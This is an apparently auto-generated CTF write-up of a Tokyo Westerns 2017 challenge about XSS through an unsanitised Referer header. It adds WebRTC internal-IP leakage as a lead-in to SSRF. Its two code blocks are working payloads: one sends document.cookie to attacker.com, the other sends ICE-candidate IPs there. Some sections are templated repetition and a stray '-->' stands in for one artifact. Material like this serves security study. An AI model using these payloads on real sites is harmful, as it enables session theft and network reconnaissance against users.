# CTF Web - Advanced Client-Side Attacks - XSS via Referer Header Injection (Tokyo Westerns 2017)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6D6204B5D8DA4CC`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xss-via-referer-header-injection-tokyo-westerns-2017
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

The HTTP Referer header is reflected into a tag (or other HTML context) without sanitization, enabling XSS. Combined with WebRTC ICE candidate leakage, this enables discovery of the server's internal IP for subsequent SSRF to localhost-restricted endpoints.

## Concept

Apply the documented XSS via Referer Header Injection (Tokyo Westerns 2017) technique when a challenge shows the same pattern.

## Objective

Apply the documented XSS via Referer Header Injection (Tokyo Westerns 2017) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- The HTTP Referer header is reflected into a tag (or other HTML context) without sanitization, enabling XSS. Combined with WebRTC ICE candidate leakage, this enables discovery of th
- XSS via Referer Header Injection (Tokyo Westerns 2017)

## Tools

curl, python

## Phases

### analysis: Recognize XSS via Referer Header Injection (Tokyo Westerns 2017)

The HTTP Referer header is reflected into a tag (or other HTML context) without sanitization, enabling XSS. Combined with WebRTC ICE candidate leakage, this enables discovery of the server's internal IP for subsequent SSRF to localhost-restricted endpoints.

### exploitation: XSS via Referer Header Injection (Tokyo Westerns 2017)

Apply the documented xss via referer header injection (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

Documented artifact:

 -->

### analysis: XSS via Referer Header Injection (Tokyo Westerns 2017) (implementation 2)

Apply the documented xss via referer header injection (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

```python
import requests

TARGET = "http://target/page"

# Step 1: XSS via Referer in meta refresh context
xss_payload = "javascript:fetch('https://attacker.com/?c='+document.cookie)"
r = requests.get(TARGET, headers={"Referer": xss_payload})
# If target reflects Referer into meta refresh, victim browser executes the JS
```

### analysis: XSS via Referer Header Injection (Tokyo Westerns 2017) (implementation 3)

Apply the documented xss via referer header injection (tokyo westerns 2017) technique with challenge-specific parameters and inspect the result.

```javascript
// WebRTC ICE candidates leak internal IPs without user interaction
// Inject this payload to discover internal network topology
var pc = new RTCPeerConnection({
    iceServers: [{urls: "stun:stun.l.google.com:19302"}]
});
pc.createDataChannel("");
pc.createOffer().then(o => pc.setLocalDescription(o));
pc.onicecandidate = function(ice) {
    if (!ice || !ice.candidate || !ice.candidate.candidate) return;
    // Candidate string contains internal IP: "192.168.x.x" or "10.x.x.x"
    fetch('https://attacker.com/?ip=' + encodeURIComponent(ice.candidate.candidate));
};
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xss-via-referer-header-injection-tokyo-westerns-2017

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
